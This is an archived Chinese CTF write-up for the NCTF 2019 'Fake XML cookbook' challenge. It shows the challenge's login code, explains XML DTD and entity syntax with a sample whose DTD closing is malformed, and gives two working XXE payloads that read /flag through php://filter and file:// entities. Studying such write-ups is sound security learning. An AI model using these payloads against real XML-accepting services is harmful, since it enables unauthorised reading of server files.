---
title: Web入门-XXE初探
author: Monoceros406
blog_name: The Blog of Monoceros406
blog_url: https://monoceros406.github.io/
source_url: https://monoceros406.github.io/2024/10/08/Web%E5%85%A5%E9%97%A8-XXE%E5%88%9D%E6%8E%A2
published_at: '2024-10-08'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- Web
summary: '[NCTF 2019]Fake XML cookbook看到代码： 1234567891011121314151617181920212223242526272829303132function doLogin(){ var
  username = $("#username").val(); //jQuery选择器 va...'
license: 版权归原作者所有
content_hash: sha256:3f48e57d046c0ba68124040cf8d837a6623e4e7adc54359c82f469e90e339766
---

> **原文标题**：Web入门-XXE初探
> **作者 / 博客**：Monoceros406（[The Blog of Monoceros406](https://monoceros406.github.io/)）
> **原文链接**：<https://monoceros406.github.io/2024/10/08/Web%E5%85%A5%E9%97%A8-XXE%E5%88%9D%E6%8E%A2>
> **发布日期**：2024-10-08 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## [NCTF 2019]Fake XML cookbook

看到代码：

```javascript
function doLogin(){
	var username = $("#username").val(); //jQuery选择器
	var password = $("#password").val();
	if(username == "" || password == ""){
		alert("Please enter the username and password!");
		return;
	}

	var data = "<user><username>" + username + "</username><password>" + password + "</password></user>";
    $.ajax({
        type: "POST",
        url: "doLogin.php",
        contentType: "application/xml;charset=utf-8",
        data: data,
        dataType: "xml",
        anysc: false,
        success: function (result) {
        	var code = result.getElementsByTagName("code")[0].childNodes[0].nodeValue;
        	var msg = result.getElementsByTagName("msg")[0].childNodes[0].nodeValue;
        	if(code == "0"){
        		$(".msg").text(msg + " login fail!");
        	}else if(code == "1"){
        		$(".msg").text(msg + " login success!");
        	}else{
        		$(".msg").text("error:" + msg);
        	}
        },
        error: function (XMLHttpRequest,textStatus,errorThrown) {
            $(".msg").text(errorThrown + ':' + textStatus);
        }
    });
}
```

XML文件格式：

```xml
<!--XML声明-->
<?xml version="1.0"?>
<!--文档类型定义-->
<!DOCTYPE people [  <!--定义此文档是 people 类型的文档-->
  <!ELEMENT people (name,age,mail)>  <!--定义people元素有3个元素-->
  <!ELEMENT name (#PCDATA)>     <!--定义name元素为“#PCDATA”类型-->
  <!ELEMENT age (#PCDATA)>   <!--定义age元素为“#PCDATA”类型-->
  <!ELEMENT mail (#PCDATA)>   <!--定义mail元素为“#PCDATA”类型-->
]]]>
<!--文档元素-->
<people>
  <name>john</name>
  <age>18</age>
  <mail>john@qq.com</mail>
</people>
```

对于DTD实体声明为：

```xml
<!DOCTYPE 根元素 [定义内容]>
<!ENTITY 实体名 "实体值">
```

本题有两种Payload：

```xml
<!DOCTYPE root[
	<!ENTITY  xxe SYSTEM "php://filter/read=convert.base64-encode/resource=/flag">
]>
<user>
    <username>&xxe;</username>
	<password>1</password>
</user>

<?xml version="1.0"?>
<!DOCTYPE note [<!ENTITY xxe SYSTEM "file:///flag">]>
<user>
    <username>&xxe;</username>
    <password>password</password>
</user>
```
